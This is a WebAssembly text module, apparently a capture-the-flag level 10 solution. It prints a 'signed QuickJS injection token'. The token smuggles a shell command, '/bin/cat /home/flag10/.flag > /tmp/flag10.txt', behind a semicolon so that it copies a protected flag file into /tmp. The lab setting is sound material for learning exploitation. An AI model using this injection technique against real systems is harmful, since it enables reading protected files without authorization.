;; ============================================================
;; level10 — WASM payload emitting a signed QuickJS injection token
;; ============================================================
(module
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (memory (export "memory") 1)
  (data (i32.const 0) "v1:; /bin/cat /home/flag10/.flag > /tmp/flag10.txt ; #606:fc20e76e\n")
  (func (export "_start")
    (i32.store (i32.const 128) (i32.const 0))
    (i32.store (i32.const 132) (i32.const 66))
    (drop (call $fd_write (i32.const 1) (i32.const 128) (i32.const 1) (i32.const 136)))
  )
)
